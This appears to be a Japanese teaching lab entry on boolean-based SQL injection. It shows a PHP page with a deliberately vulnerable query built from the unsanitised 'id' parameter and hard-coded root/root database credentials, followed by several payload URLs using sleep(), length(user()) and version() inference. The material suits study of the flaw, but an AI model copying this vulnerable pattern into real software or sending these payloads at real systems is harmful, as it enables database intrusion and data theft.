## SQLインジェクション-03

booleanベースのSQLインジェクション

## 脆弱なソースコード (PHP) 

```
<?php
function connectDB(){
    $dbserver = "mysql:host=mysql; dbname=vuln; charset=utf8";
    $dbusername = "root";
    $dbpassword = "root";
    try {
        $GLOBALS['pdo'] = new PDO($dbserver, $dbusername, $dbpassword);
        $GLOBALS['pdo']->setAttribute(PDO::ATTR_ERRMODE,PDO::ERRMODE_EXCEPTION);
    } catch (PDOException $e) {
        $msg = $e->getMessage();
    }
}
if(isset($_GET['id'])){
    connectDB();
    $id = filter_input(INPUT_GET,"id");
    try {
        $sql = "SELECT * FROM users where id =".$id." limit 1";
        $stmt = $pdo->prepare($sql);
        $stmt->execute();
	    $user = $stmt->fetch();
        if($user['id']){
            echo "<div class=\"main\">id ". $id ." is exist</div>";
        }else{
            echo "<div class=\"main\">id ". $id ." is not exist</div>";
        }
    } catch (PDOException $e) {
        $msg = $e->getMessage();
    }
}else {
    echo "usage: ?id=1";
    echo "<br>";
    highlight_file(__FILE__);
}
?>
```

## 攻撃方法

`/users/user.php?id=2-sleep(1)`

`/users/user.php?id=20-length(user())`

`/users/user.php?id=7-if(version()%20like%20concat(0x3825),1,0)`

`/users/user.php?id=7-if(version()%20like%20concat(0x382e302e3330),1,0)`

`/users/user.php?id=7-if(version()=concat(0x382e302e3330),1,0)`

